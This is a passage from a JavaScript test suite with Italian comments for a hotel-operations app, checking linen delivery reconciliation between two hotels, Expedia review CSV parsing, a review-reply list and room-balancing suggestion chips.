  ok('01/09 SoulArt: ha portato 318',            r0109.portato, 318);
  ok('attesi 318, non 436',                      r0109.dovuto, 318);
  ok('e si dice da dove vengono: il giro del 29/08', r0109.dataPrec, '29/08/2026');
  ok('quindi in pari e\' corretto',              _biaTxtDelta(r0109.delta), 'in pari');
  // 436 non deve sparire, ma non e' il termine di confronto: sono i sacchi che escono quel
  // giorno e che Raimondo riportera' al giro DOPO.
  ok('436 e\' lo sporco uscito quel giorno',     r0109.uscito, 436);
  ok('e non entra nella differenza',             r0109.portato - r0109.dovuto, 0);

  // ── Le due strutture non si mescolano ──
  // Il 01/09 esiste su tutte e due: se l'atteso pescasse dall'hotel sbagliato, il Boutique
  // verrebbe confrontato con i 318 di SoulArt e mostrerebbe un ammanco inventato di -228.
  var b0109 = riga('bh', '01/09/2026');
  ok('01/09 Boutique guarda il suo 27/08',       b0109.dataPrec, '27/08/2026');
  ok('attesi 95, non i 318 di SoulArt',          b0109.dovuto, 95);
  ok('differenza -5',                            b0109.delta, -5);

  // ── Il primo giro non ha con cosa confrontarsi, e lo dice ──
  ok('20/08 SoulArt non ha un atteso',           riga('sa', '20/08/2026').dovuto, null);
  ok('ne\' una data precedente',                 riga('sa', '20/08/2026').dataPrec, null);
  ok('e nessuna differenza inventata',           riga('sa', '20/08/2026').delta, null);

  // ── Lo storico copre entrambe le strutture ──
  var tutti = _biaGiriTutti();
  ok('l\'elenco le mostra insieme',              tutti.length, SA.length + BH.length);
  ok('dalla piu\' recente',                      tutti[0].data, '03/09/2026');
  ok('e contiene tutte e due',
     [_biaH(tutti[0]), 'bh'].length && tutti.filter(function (g) { return _biaH(g) === 'bh'; }).length, BH.length);

  // ── Il riepilogo non puo' divergere dal saldo mostrato sopra ──
  Object.keys(BIA_HOTELS).forEach(function (k) {
    var r = _biaRiepilogoPortato(k);
    ok(k + ': portato - atteso coincide col saldo', r.portato - r.dovuto, _biaTot(_biaSaldo(k)));
  });
  ok('SoulArt: portato in tutto',                _biaRiepilogoPortato('sa').portato, 2066);
  ok('su quanto era atteso',                     _biaRiepilogoPortato('sa').dovuto, 2374);
  // Il primo giro dei dati di prova ha ricevuto 0, come quello vero del 20/08/2026: dal
  // 07/09 e' classificato "non registrato" invece che "senza termine di confronto" — resta
  // fuori dal conto per il motivo giusto, ed e' il motivo che il pannello dichiara.
  var rSA = _biaRiepilogoPortato('sa');
  ok('il primo giro resta fuori dal conto',      rSA.senzaConfronto + rSA.nonRegistrati, 1);
  ok('e ne dice il motivo: dato mai inserito',   rSA.nonRegistrati, 1);

  // ── Un rientro IN PIU' non e' un ammanco: e' VERDE, numero e riga ──
  // Il 25/08 mostrava "+3" in rosso come una perdita; una versione intermedia lo faceva
  // ambra — meglio, ma pur sempre un colore d'allarme su una cosa che non e' un problema.
  // Solo un ammanco e' rosso; in pari e rientro in piu' sono tutti e due verdi.
  ok('+3 e\' verde',                             _biaColDelta(3), 'var(--green)');
  ok('un ammanco resta rosso',                   _biaColDelta(-66), 'var(--red)');
  ok('in pari resta verde',                      _biaColDelta(0), 'var(--green)');
  ok('nessun ambra nella scala',
     [-9, -1, 0, 1, 9].map(_biaColDelta).join(',').indexOf('amber'), -1);
  // La RIGA deve dire la stessa cosa del numero: colorare solo il numero lasciava un "+8"
  // verde sopra una riga tinta di rosso.
  ok('riga di un ammanco: rossa',                _biaBgDelta(-11), 'rgba(192,53,42,.06)');
  ok('riga di un rientro in piu\': verde',       _biaBgDelta(8), 'rgba(46,125,50,.09)');
  ok('riga in pari: non tinta',                  _biaBgDelta(0), '');
  ok('e senza confronto nemmeno',                _biaBgDelta(null), '');
  ok('riga e numero concordano sempre',
     [-19, -1, 0, 3, 8].every(function (d) {
       var verde = _biaColDelta(d) === 'var(--green)';
       var rigaVerde = _biaBgDelta(d) === 'rgba(46,125,50,.09)';
       return d < 0 ? (!verde && _biaBgDelta(d) === 'rgba(192,53,42,.06)')
            : d === 0 ? (verde && _biaBgDelta(d) === '')
            : (verde && rigaVerde);
     }), true);
  // L'avviso in cima alla tabella diceva "sono rientrati N pezzi in piu'" dentro un
  // riquadro rosso d'allarme: la stessa contraddizione, sul testo invece che sul numero.
  ok('avviso di ammanco: rosso',                 /var\(--red\)/.test(_biaStileMsg(-66)), true);
  ok('avviso di rientro in piu\': verde',        /var\(--green\)/.test(_biaStileMsg(8)), true);
  ok('e non e\' rosso',                          /var\(--red\)/.test(_biaStileMsg(8)), false);

  _bia = _prima; _biaHotel = _prevHotel;
})();

sez('Biancheria: non solo quanto porta Raimondo, ma COSA');
// Il totale da solo non basta: "-66" non dice se mancano le federe o i teli doccia, che e'
// la sola informazione con cui si puo' contestare qualcosa al fornitore o cercare i pezzi
// in albergo. I dati per voce c'erano gia' (ricevuto/consegnato sono oggetti indicizzati
// per tipologia): la vista li sommava e li buttava via.
(function () {
  var _prima = _bia, _prevHotel = _biaHotel;
  function mk(a) { var o = _biaVuote(); BIA_VOCI_GIRO.forEach(function (v, i) { o[v] = a[i] || 0; }); return o; }
  //                                    matr sing fed viso bidet telo scend
  _bia = { consumi: [], giri: [
    { id: 'sa0', hotel: 'sa', data: '29/08/2026', consegnato: mk([60, 20, 90, 70, 50, 20, 8]), ricevuto: mk([55, 18, 80, 66, 48, 18, 7]), ts: 1 },
    { id: 'sa1', hotel: 'sa', data: '01/09/2026', consegnato: mk([70, 25, 100, 80, 55, 25, 10]), ricevuto: mk([60, 20, 90, 70, 50, 20, 8]), ts: 2 },
    { id: 'sa2', hotel: 'sa', data: '03/09/2026', consegnato: mk([40, 15, 60, 45, 30, 15, 6]), ricevuto: mk([64, 25, 88, 74, 52, 25, 10]), ts: 3 },
    { id: 'bh1', hotel: 'bh', data: '01/09/2026', consegnato: mk([20, 10, 30, 25, 18, 8, 4]), ricevuto: mk([0, 0, 0, 0, 0, 0, 0]), ts: 4 },
    { id: 'bh2', hotel: 'bh', data: '03/09/2026', consegnato: mk([18, 8, 26, 22, 15, 7, 3]), ricevuto: mk([20, 10, 28, 25, 18, 8, 4]), ts: 5 }
  ] };
  _biaHotel = 'sa';
  var giro = function (id) { return _bia.giri.filter(function (g) { return g.id === id; })[0]; };
  // Se la voce non c'e' si torna un segnaposto invece di undefined: un controllo deve
  // FALLIRE, non schiantare la suite nascondendo tutto quello che viene dopo.
  var voce = function (righe, v) {
    return righe.filter(function (r) { return r.voce === v; })[0] ||
           { voce: '(mancante: ' + v + ')', portato: '(assente)', dovuto: '(assente)', delta: '(assente)' };
  };

  // ── Il dettaglio non puo' contraddire il totale della riga ──
  var det = _biaDettaglioGiro(giro('sa2'));
  var riga = _biaRigaGiro(giro('sa2'));
  ok('la somma del dettaglio e\' il totale mostrato',
     det.reduce(function (t, r) { return t + r.portato; }, 0), riga.portato);
  ok('e lo stesso per il dovuto',
     det.reduce(function (t, r) { return t + r.dovuto; }, 0), riga.dovuto);
  ok('e per la differenza',
     det.reduce(function (t, r) { return t + r.delta; }, 0), riga.delta);

  // ── Il dovuto per voce viene dal giro precedente della STESSA struttura ──
  ok('03/09: le federe attese sono le 100 uscite il 01/09', voce(det, 'Federa').dovuto, 100);
  ok('ne sono tornate 88',                                  voce(det, 'Federa').portato, 88);
  ok('quindi ne mancano 12',                                voce(det, 'Federa').delta, -12);
  // Il Boutique ha un giro nello stesso giorno: se il dovuto pescasse dall'hotel sbagliato
  // le sue federe verrebbero confrontate con le 100 di SoulArt invece che con le sue 30.
  ok('Boutique 03/09: federe attese 30, non 100',
     voce(_biaDettaglioGiro(giro('bh2')), 'Federa').dovuto, 30);

  // ── Il primo giro non inventa un confronto ──
  var primo = _biaDettaglioGiro(giro('bh1'));
  ok('primo giro: nessun dovuto per voce',   voce(primo, 'Federa').dovuto, null);
  ok('e nessuna differenza',                 voce(primo, 'Federa').delta, null);
  ok('la tabella nasconde le colonne del confronto',
     /Doveva portare/.test(_biaTabellaVoci(primo, false)), false);
  ok('e le mostra quando il confronto c\'e\'',
     /Doveva portare/.test(_biaTabellaVoci(det, true)), true);

  // ── Le voci ferme non sporcano il dettaglio ──
  // Senza un giro precedente non c'e' un dovuto, quindi restano solo le voci che si sono
  // davvero mosse. (Con un dovuto la regola e' un'altra, vedi il controllo qui sotto.)
  var soloFedere = _biaDettaglioGiro({ hotel: 'bh', data: '20/08/2026',
    consegnato: _biaVuote(), ricevuto: mk([0, 0, 12, 0, 0, 0, 0]) });
  ok('si mostrano solo le voci che si sono mosse', soloFedere.length, 1);
  ok('ed e\' quella giusta',                       soloFedere[0].voce, 'Federa');
  // Ma una voce ATTESA e non tornata non deve sparire: e' l'ammanco piu' grave, ed e'
  // esattamente la riga che si va a cercare. Il filtro guarda anche il dovuto.
  var nulla = _biaDettaglioGiro({ hotel: 'sa', data: '05/09/2026',
    consegnato: _biaVuote(), ricevuto: _biaVuote() });
  ok('una voce attesa e mai tornata resta in elenco', voce(nulla, 'Federa').portato, 0);
  ok('col suo dovuto',                                voce(nulla, 'Federa').dovuto, 60);
  ok('e l\'ammanco pieno',                            voce(nulla, 'Federa').delta, -60);

  // ── L'aggregato non puo' contraddire il saldo del pannello sopra ──
  var agg = _biaTotPerVoce('sa');
  ok('somma delle differenze per voce = saldo',
     agg.reduce(function (t, r) { return t + r.delta; }, 0), _biaTot(_biaSaldo('sa')));
  ok('e il portato totale = quello del riepilogo',
     agg.reduce(function (t, r) { return t + r.portato; }, 0), _biaRiepilogoPortato('sa').portato);
  ok('come il dovuto',
     agg.reduce(function (t, r) { return t + r.dovuto; }, 0), _biaRiepilogoPortato('sa').dovuto);
  // 29/08 e' il primo giro di SoulArt: i suoi 80 federe rientrate non hanno un termine di
  // confronto e restano fuori, esattamente come nel riepilogo e nel saldo.
  ok('il primo giro resta fuori anche qui', voce(agg, 'Federa').portato, 90 + 88);
  ok('l\'ammanco si concentra sulle federe',  voce(agg, 'Federa').delta, -12);
  ok('i lenzuoli singoli sono in pari',       voce(agg, 'Lenzuolo singolo').delta, 0);

  // ── L'ordine e' quello con cui si contano i pezzi, non quello del foglio camera ──
  ok('prima voce del dettaglio', agg[0].voce, BIA_VOCI_GIRO[0]);
  ok('e sono tutte e sette',     agg.length, BIA_VOCI_GIRO.length);

  _bia = _prima; _biaHotel = _prevHotel;
})();

sez('Biancheria: andamento per la direzione e strutture separate');
// Lo storico mescolava i giri delle due strutture in ordine di data. Sembrava dare piu'
// informazione e invece ne toglieva: la catena di confronto e' PER STRUTTURA, quindi due
// righe della stessa data ("03/09 SoulArt … i sacchi del 01/09" seguita da "03/09 Boutique
// … i sacchi del 01/09") si leggevano come la stessa cosa scritta due volte.
(function () {
  var _prima = _bia, _prevHotel = _biaHotel;
  function mk(a) { var o = _biaVuote(); BIA_VOCI_GIRO.forEach(function (v, i) { o[v] = a[i] || 0; }); return o; }
  _bia = { consumi: [], giri: [
    { id: 'a', hotel: 'sa', data: '22/08/2026', consegnato: mk([80, 30, 110, 90, 60, 28, 12]), ricevuto: mk([0, 0, 0, 0, 0, 0, 0]), ts: 1 },
    { id: 'b', hotel: 'sa', data: '25/08/2026', consegnato: mk([75, 28, 105, 85, 58, 26, 11]), ricevuto: mk([78, 30, 108, 88, 60, 28, 12]), ts: 2 },
    { id: 'c', hotel: 'sa', data: '29/08/2026', consegnato: mk([70, 25, 100, 80, 55, 25, 10]), ricevuto: mk([70, 26, 95, 80, 55, 25, 10]), ts: 3 },
    { id: 'd', hotel: 'bh', data: '25/08/2026', consegnato: mk([25, 10, 35, 28, 20, 9, 5]), ricevuto: mk([0, 0, 0, 0, 0, 0, 0]), ts: 4 },
    { id: 'e', hotel: 'bh', data: '29/08/2026', consegnato: mk([22, 9, 30, 25, 18, 8, 4]), ricevuto: mk([23, 10, 32, 26, 19, 9, 5]), ts: 5 }
  ] };
  _biaHotel = 'sa';

  // ── La serie per il report ──
  var serie = _biaAndamento('sa');
  ok('il primo giro non entra nella serie',      serie.length, 2);
  ok('parte dal 25/08',                          serie[0].data, '25/08/2026');
  ok('doveva riportare i sacchi del 22/08',      serie[0].dovuto, 410);
  ok('ne ha riportati 404',                      serie[0].portato, 404);
  ok('resa poco sotto il 100%',                  Math.round(serie[0].resa * 1000) / 10, 98.5);
  ok('il cumulato somma nel tempo',              serie[1].cumulato, serie[0].delta + serie[1].delta);
  // Il cumulato dell'ultima riga DEVE essere il saldo del pannello: sono lo stesso numero
  // detto in due posti, e se divergessero il report contraddirebbe la dashboard.
  ok('e chiude sul saldo del pannello',          serie[serie.length - 1].cumulato, _biaTot(_biaSaldo('sa')));
  ok('la resa e\' nulla se non era uscito niente',
     _biaAndamento('sa').concat([{ resa: null }]).slice(-1)[0].resa, null);

  // ── Ogni struttura ha la sua catena ──
  var sB = _biaAndamento('bh');
  ok('Boutique: un solo giro confrontabile',     sB.length, 1);
  ok('confrontato coi SUOI sacchi del 25/08',    sB[0].dovuto, 132);
  ok('non con i 410 di SoulArt',                 sB[0].dovuto === 410, false);
  ok('e il suo cumulato e\' il suo saldo',       sB[0].cumulato, _biaTot(_biaSaldo('bh')));

  // ── Il report non inventa e non perde giri ──
  var somma = function (h, campo) {
    return _biaAndamento(h).reduce(function (t, r) { return t + r[campo]; }, 0);
  };
  ok('SoulArt: portato della serie = riepilogo',  somma('sa', 'portato'), _biaRiepilogoPortato('sa').portato);
  ok('SoulArt: dovuto della serie = riepilogo',   somma('sa', 'dovuto'), _biaRiepilogoPortato('sa').dovuto);
  ok('Boutique: portato della serie = riepilogo', somma('bh', 'portato'), _biaRiepilogoPortato('bh').portato);

  // ── Il grafico non etichetta le barre coi numeri ──
  // Una barra "99%" accanto a un "98,5%" in tabella fa sembrare sbagliato il documento:
  // il grafico da' la forma, i numeri li da' la tabella.
  var svg = _biaGraficoResa(serie, 470, 86);
  ok('il grafico esiste',                        /<rect/.test(svg), true);
  ok('una barra per giro',                       (svg.match(/<rect/g) || []).length, serie.length);
  ok('le date sono sotto le barre',              /25\/08/.test(svg), true);
  // Restano solo le due etichette degli assi (50% e 100%), nessuna sopra le barre.
  ok('nessuna percentuale sulle barre',          (svg.match(/>\d+%</g) || []).join(','), '>50%<,>100%<');

  // ── Storico consegne del pulito: una struttura e un mese alla volta (24/09/2026) ──
  // Prima le due strutture stavano una sotto l'altra in tabelle da cinque colonne. Ora si
  // sceglie la struttura e il mese; per ogni consegna una pastiglia con l'esito.
  _biaGiroAperto = new Set(); _biaVociAperte = false;
  var box = { innerHTML: '' }, vero = document.getElementById;
  document.getElementById = function (id) { return id === 'bia-content' ? box : null; };
  var ridisegna = function () { try { biaRender(); } finally { document.getElementById = vero; } document.getElementById = function (id) { return id === 'bia-content' ? box : null; }; };
  var righeIn = function () { return (box.innerHTML.match(/onclick="biaToggleGiro\(/g) || []).length; };
  var meseSA = _biaYm(_biaGiri('sa')[0].data);
  _biaHotel = 'sa'; _biaStoHotel = 'sa'; _biaStoMese = meseSA; _biaStoTutte = false;
  // Di default lo storico e' CHIUSO (15/11/2026): solo l'intestazione, che lo apre.
  ok('lo storico parte chiuso',                  _biaStoAperto, false);
  ridisegna();
  ok('chiuso: nessuna consegna in vista',        righeIn(), 0);
  ok('chiuso: l\'intestazione lo apre',          /onclick="biaToggleSto\(\)"[^>]*>[\s\S]{0,80}Storico consegne del pulito/.test(box.innerHTML), true);
  _biaStoAperto = true;
  ridisegna();
  ok('il pannello si chiama Storico consegne del pulito', /Storico consegne del pulito/.test(box.innerHTML), true);
  ok('SoulArt: le sue 3 consegne, non quelle del Boutique', righeIn(), 3);
  _biaHotel = 'bh'; ridisegna();
  ok('Boutique: le sue 2 consegne',                    righeIn(), 2);
  // La frase del mese ("mancano N pezzi") non c'e' dove c'e' il Conteggio a scorrere: SoulArt dal
  // 15/11/2026, Boutique dal 25/11/2026. La vecchia strada resta per chi non ha il conteggio.
  ok('Boutique: niente frase del mese',              /Raimondo ha riportato|mancano <span|nessuna consegna ancora confrontabile|Nelle consegne:/.test(box.innerHTML), false);
  var csBh = BIA_CONTA_HOTELS.bh; delete BIA_CONTA_HOTELS.bh;
  try {
    ridisegna();
    ok('senza conteggio la frase del mese c\'e\'',    /Raimondo ha riportato|nessuna consegna ancora confrontabile/.test(box.innerHTML), true);
    ok('senza conteggio Pezzi non rientrati si apre dallo storico', /biaToggleStoSaldo\(\)/.test(box.innerHTML), true);
  } finally { BIA_CONTA_HOTELS.bh = csBh; }
  _biaHotel = 'sa'; ridisegna();
  ok('SoulArt: niente frase del mese',                 /Raimondo ha riportato|mancano <span|nessuna consegna ancora confrontabile|Nelle consegne:/.test(box.innerHTML), false);
  ok('SoulArt: le consegne restano',                   righeIn(), 3);
  _biaHotel = 'bh'; ridisegna();
  // Il conto del mese sta sulle sole consegne confrontabili, come il saldo del pannello.
  var stB = _biaStorico('bh', meseSA);
  ok('il mese del Boutique torna col suo riepilogo',   stB.saldo, _biaRiepilogoPortato('bh').saldo);
  // Esiti in parole.
  ok('esito: mancano',        _biaEsitoConsegna({ registrato: true, dovuto: 10, delta: -3 }).txt, 'Mancano 3 pezzi');
  ok('esito: in piu\'',       _biaEsitoConsegna({ registrato: true, dovuto: 10, delta: 2 }).txt, 'Tutto riportato · 2 in più');
  ok('esito: non registrata', _biaEsitoConsegna({ registrato: false }).txt, 'Manca cosa ha portato');
  ok('esito: prima consegna', _biaEsitoConsegna({ registrato: true, dovuto: null }).txt, 'Prima consegna');
  // Di norma si vedono solo le ultime 4 consegne del mese.
  ok('mostra le ultime 4',                             BIA_STO_VISTE, 4);
  ok('il mese di partenza e\' quello corrente',        _biaStoMesi('sa')[0] >= _biaYmOggi(), true);
  document.getElementById = vero;
  _biaStoHotel = ''; _biaStoMese = '';
  ok('c\'e\' il pulsante del report',                   /Report per la direzione/.test(box.innerHTML), true);
  ok('col conteggio niente Pezzi non rientrati',      /biaToggleStoSaldo\(\)/.test(box.innerHTML), false);
  ok('e non e\' piu\' un riquadro a se\'',              /Pezzi non rientrati — totale da inizio/.test(box.innerHTML), false);
  // La fisarmonica dello storico non esiste piu' (07/09/2026), quindi non c'e' piu' niente da
  // portare in vista aprendola. La regola resta valida per gli altri pannelli che si aprono:
  // il contenitore che scorre e' `.content`, non la finestra — vedi _qmPortaInVista.
  ok('portare un pannello in vista usa il contenitore giusto',
     /_qmScroller|\.content/.test(String(_qmPortaInVista)), true);
  ok('aprire una riga NON sposta l\'occhio',     /_qmSenzaSalto/.test(String(biaToggleGiro)), true);

  _bia = _prima; _biaHotel = _prevHotel;
})();

// ─────────────────────────────────────────────────────────────────────────────
sez('Recensioni Expedia: l\'export si carica comunque sia separato');
// Expedia Partner Central esportava separato da TAB e ora esporta separato da VIRGOLA,
// coi campi fra virgolette. Il parser splittava solo sul TAB: un export CSV dava UNA
// colonna sola, 'review_rating' non si trovava mai e la vista diceva "Nessuna recensione
// trovata nel file" — un file valido rifiutato senza dire perche'. Nomi inventati.
(function () {
  var COLONNE = 'review_date,brand_type,review_by,review_rating,review_title,review_text,' +
                'review_response_date,review_response_by,review_response';
  // La terza recensione ha VIRGOLE nel testo: e' quella che smaschera uno split ingenuo.
  var RIGHE = [
    ['Aug 22, 2026', 'Hotels',  'Rossi Mario',  '10 out of 10', '', '',                                              '', '', ''],
    ['Jul 14, 2026', 'Expedia', 'Bianchi Anna', '4 out of 10',  '', 'Camera piccola',                                 '', '', 'Gentile ospite, grazie.'],
    ['Jun 5, 2026',  'Orbitz',  'Verdi Luca',   '8 out of 10',  '', 'Bella posizione, personale gentile, tornero\'.', '', '', '']
  ];
  function componi(sep, quote) {
    var q = function (v) { return quote ? '"' + v + '"' : v; };
    return [COLONNE.split(',').map(q).join(sep)]
      .concat(RIGHE.map(function (r) { return r.map(q).join(sep); })).join('\n') + '\n';
  }
  var csv = componi(',', true), tsv = componi('\t', false), scv = componi(';', true);

  var a = revExpParseTsv(csv);
  ok('il CSV virgolettato viene letto',            a.length, 3);
  ok('il TSV continua a funzionare',               revExpParseTsv(tsv).length, 3);
  ok('e anche il punto e virgola (Excel it)',      revExpParseTsv(scv).length, 3);
  // Senza un parser vero, il testo con le virgole finirebbe spezzato su piu' colonne
  // e le colonne dopo slitterebbero: il voto non sarebbe piu' il voto.
  // Letture difensive: se il parser torna a non leggere niente devono fallire TUTTI i
  // controlli qui sotto, non fermarsi al primo con un'eccezione che si porta via il resto.
  var campo = function (righe, chi, col) {
    var r = righe.filter(function (x) { return x['review_by'] === chi; })[0];
    return r ? r[col] : '(riga assente)';
  };
  ok('il testo con le virgole resta intero',       campo(a, 'Verdi Luca', 'review_text'), 'Bella posizione, personale gentile, tornero\'.');
  ok('e il voto della stessa riga resta il suo',   campo(a, 'Verdi Luca', '_score'), 8);
  ok('ordinate dalla piu\' recente',               (a[0] || {})['review_by'], 'Rossi Mario');
  ok('il voto si legge da "N out of 10"',          (a[0] || {})._score, 10);
  ok('le date sono tutte valide',                  a.every(function (r) { return r._dateTs > 0; }), true);
  ok('chi ha gia\' una risposta e\' segnato',      a.filter(function (r) { return r._hasReply; }).length, 1);
  ok('il canale arriva da brand_type',             (a[0] || {})._brand, 'Hotels');
  // Le due forme devono dare lo STESSO risultato, non solo lo stesso numero di righe.
  ok('CSV e TSV danno gli stessi voti',            revExpParseTsv(tsv).map(function (r) { return r._score; }).join(','),
                                                   a.map(function (r) { return r._score; }).join(','));
  ok('una riga vuota in fondo non conta',          revExpParseTsv(csv + '\n\n').length, 3);
  ok('file vuoto: nessuna recensione, nessun errore', revExpParseTsv('').length, 0);

  // Il messaggio deve dire COSA si e' trovato: e' la differenza fra "file sbagliato" e
  // "il formato dell'export e' cambiato di nuovo", che hanno rimedi opposti.
  ok('file vuoto lo dice',                         /vuoto/.test(_revExpDiagnosi('')), true);
  var altro = 'data,ospite,voto\n"1 gen","Rossi","9"\n';
  ok('colonne sbagliate: nomina quella che manca', /review_rating/.test(_revExpDiagnosi(altro)), true);
  ok('e elenca quelle trovate',                    /ospite/.test(_revExpDiagnosi(altro)), true);
  ok('colonne giuste ma zero righe: lo distingue', /nessuna riga/.test(_revExpDiagnosi(COLONNE + '\n')), true);
})();

// ---------------------------------------------------------------------------
sez('Recensioni: elenco «Da rispondere» (composizione Registration Cards, 28/11/2026)');
(function () {
  // Nomi inventati. L'elenco del riquadro grande deve contare ESATTAMENTE come il numero
  // «Senza risposta» di ogni pagina: Booking tiene anche quelle segnate inviate (il CSV non ha
  // ancora la risposta), Expedia no. Un criterio diverso farebbe dire al titolo un numero e al
  // riquadro un altro.
  var rec = [
    { id: 'a', _hasReply: false, _dateTs: 100 },
    { id: 'b', _hasReply: true,  _dateTs: 300 },
    { id: 'c', _hasReply: false, _dateTs: 200 },
    { id: 'd', _hasReply: false, _dateTs: 400 },
    { id: 'e', _hasReply: false, _dateTs: 50 }
  ];
  var inviate = { c: true, e: 'not_needed' };
  var k = function (r) { return r.id; };
  var ids = function (l) { return l.map(function (r) { return r.id; }).join(''); };
  ok('Booking: fuori risposte e «non necessaria», dentro le segnate inviate, dalla più recente',
     ids(_revDaRispondere(rec, k, inviate, false)), 'dca');
  ok('Expedia: fuori anche le segnate inviate', ids(_revDaRispondere(rec, k, inviate, true)), 'da');
  ok('senza registro delle inviate non si rompe', ids(_revDaRispondere(rec, k, null, true)), 'dcae');
  ok('elenco vuoto: nessun errore', _revDaRispondere(null, k, inviate).length, 0);
  ok('titolo con zero', _revVerdetto(0), 'Tutte con risposta');
  ok('titolo con una', _revVerdetto(1), '1 recensione da rispondere');
  ok('titolo con quattro', _revVerdetto(4), '4 recensioni da rispondere');
  ok('giorno breve', _revGg(new Date(2026, 10, 5, 12)), '5/11');
})();

// ─────────────────────────────────────────────────────────────────────────────
sez('Bilanciamento camere: le chip dicono dove ci sono suggerimenti');
// Le partenze scritte nella chip dicono se il giorno e' STORTO, non se c'e' qualcosa da
// fare: sono due cose diverse, e per sapere la seconda bisognava aprire i giorni uno per
// uno. Un giorno con le partenze in pari puo' avere mosse (il motore guarda anche il
// carico) e un giorno rosso puo' non averne nessuna. Camere inventate, date 2027 cosi'
// nessun giorno e' "oggi".
(function () {
  var _piano = pianoData, _nav = pianoNavIdx;
  var NOMI = ['Gio 3/9', 'Ven 4/9', 'Sab 5/9', 'Dom 6/9', 'Lun 7/9', 'Mar 8/9', 'Mer 9/9'];
  var G = NOMI.map(function (n, i) {
    return { label: n, data: String(3 + i).padStart(2, '0') + '/09/2027',
             soulart: { partenze: [], fermate: [], cambi: [], arrivi: [] },
             boutique: { partenze: [], fermate: [], cambi: [], arrivi: [] },
             liborio: { partenze: [], fermate: [], cambi: [], arrivi: [] } };
  });
  var CELLE = { 'Art 12': ['F', 'P', '.', '.', '.', 'A', 'F'],
                'Art 14': ['F', 'F', 'C', 'C', 'P', 'A', 'F'],
                'Art 16': ['F', 'F', 'C', 'C', 'F', 'F', 'F'] };
  var CHIAVE = { F: 'fermate', P: 'partenze', C: 'cambi', A: 'arrivi' };
  Object.keys(CELLE).forEach(function (r) {
    CELLE[r].forEach(function (c, i) { if (CHIAVE[c]) G[i].soulart[CHIAVE[c]].push(r); });
  });
  pianoData = { stampato: '03/09/2027', giorni: G, incArr: [], incPar: [],
                tipi: { 'Art 12': 'AS DLX DP', 'Art 14': 'AS DLX DP', 'Art 16': 'AS SUP' } };
  pianoNavIdx = 0;

  var html = renderHkSuggestions(0);
  var chips = [], re = /<button onclick="hkGiorno\((\d+)\)" title="([^"]*)"[^>]*>([\s\S]*?)<\/button>/g, m;
  while ((m = re.exec(html))) chips.push({ i: +m[1], tip: m[2], txt: m[3].replace(/<[^>]*>/g, ' ').replace(/\s+/g, ' ').trim() });
  ok('c\'e\' una chip per ogni giorno', chips.length, 7);

  // Quante mosse DICHIARA la chip.
  function dichiarate(t) {
    if (/\b1 mossa\b/.test(t)) return 1;
    var mm = t.match(/\b(\d+) mosse\b/);
    return mm ? +mm[1] : 0;
  }
  // L'INVARIANTE, il motivo per cui questi controlli esistono: il numero nella chip deve
  // essere quello che si trova aprendo quel giorno. Una chip che promette suggerimenti e
  // poi non ne mostra (o che tace dove invece ce ne sono) e' peggio di nessuna chip: si
  // smette di fidarsi del pannello e si torna ad aprirli tutti a mano.
  var buone = 0, conMosse = 0, senza = 0;
  chips.forEach(function (c) {
    var vero = hkSuggestMoves(1, c.i).totMosse || 0;
    if (dichiarate(c.txt) === vero) buone++;
    if (vero > 0) conMosse++; else senza++;
  });
  ok('ogni chip dichiara le mosse che il motore trova davvero', buone, 7);
  // Senza questi due, l'invariante sopra passerebbe anche con sette chip tutte a zero.
  ok('il caso di prova ha giorni con mosse',                    conMosse > 0, true);
  ok('e giorni senza',                                          senza > 0, true);

  // Partenze 0 · 1 (scarto 1 = in pari) col carico a 0 contro 3: fino al 28/10/2026 qui
  // usciva una mossa "cambia solo il carico". Il QM: tempo perso. Ora niente.
  var lun = chips.filter(function (c) { return c.i === 4; })[0];
  var dLun = hkSuggestMoves(1, 4);
  ok('lunedi\' ha le partenze in pari',        Math.abs(dLun.giorni[4].pM - dLun.giorni[4].pA) < 2, true);
  ok('e nessuna mossa per il solo carico',     dLun.totMosse || 0, 0);
  ok('e la chip lo dice col trattino',         /—/.test(lun.txt), true);
  ok('col plurale dove sono piu\' d\'una',     /\d+ mosse|1 mossa/.test(chips.map(function (c) { return c.txt; }).join(' ')), true);

  // Dove non c'e' niente si stampa un trattino, non il vuoto: una riga assente sarebbe
  // indistinguibile da un giorno non ancora calcolato, e i pulsanti avrebbero altezze
  // diverse fra loro.
  var vuote = chips.filter(function (c) { return (hkSuggestMoves(1, c.i).totMosse || 0) === 0; });
  ok('i giorni senza mosse lo dicono col trattino', vuote.every(function (c) { return /—/.test(c.txt); }), true);
  ok('e nessuno di loro dichiara un numero',        vuote.every(function (c) { return dichiarate(c.txt) === 0; }), true);

  // La didascalia al passaggio del mouse dice la stessa cosa a parole.
  var conM = chips.filter(function (c) { return dichiarate(c.txt) > 0; })[0];
  ok('la chip con mosse ha la sua didascalia',   !!conM && /spostament/.test(conM.tip), true);
  ok('e quella senza dice che non ce ne sono',   /nessuno spostamento/.test(vuote[0].tip), true);

  // Il giorno aperto non si ricalcola due volte: il suo conteggio arriva da `s`, e deve
  // combaciare lo stesso con quello degli altri.
  var aperta = chips.filter(function (c) { return c.i === 0; })[0];
  ok('anche il giorno aperto dichiara il suo numero', dichiarate(aperta.txt), hkSuggestMoves(1, 0).totMosse || 0);

  pianoData = _piano; pianoNavIdx = _nav;
})();

// ─────────────────────────────────────────────────────────────────────────────
sez('Bilanciamento camere: chi resta oltre il Piano non parte l\'ultimo giorno');
// 28/10/2026. Due proposte "Art 12 → Art 14, Dom 1/11 → Mar 3/11" e "Art 6 → Art 14, Dom
// 1/11 → Mar 3/11", una sotto l'altra. Il Piano finiva martedi' 3/11 e i due ospiti
// partivano il 5/11: un soggiorno ancora aperto all'ultimo giorno veniva scritto come se
// partisse quel giorno. E le due proposte erano la stessa mossa (stesse date, stesso
// effetto): eseguita una, l'altra non ha piu' posto.
(function () {
  var _piano = pianoData;
  var NOMI = ['Mer 28/10', 'Gio 29/10', 'Ven 30/10', 'Sab 31/10', 'Dom 1/11', 'Lun 2/11', 'Mar 3/11'];
  var G = NOMI.map(function (n, i) {
    var d = new Date(2027, 9, 28 + i, 12);
    return { label: n, data: String(d.getDate()).padStart(2, '0') + '/' + String(d.getMonth() + 1).padStart(2, '0') + '/2027',
             soulart: { partenze: [], fermate: [], cambi: [], arrivi: [] },
             boutique: { partenze: [], fermate: [], cambi: [], arrivi: [] },
             liborio: { partenze: [], fermate: [], cambi: [], arrivi: [] } };
  });
  // Dal 28/10/2026 si propongono solo mosse che migliorano le partenze, e spostare da solo
  // un soggiorno che continua oltre il Piano non ne cambia nessuna: il soggiorno aperto
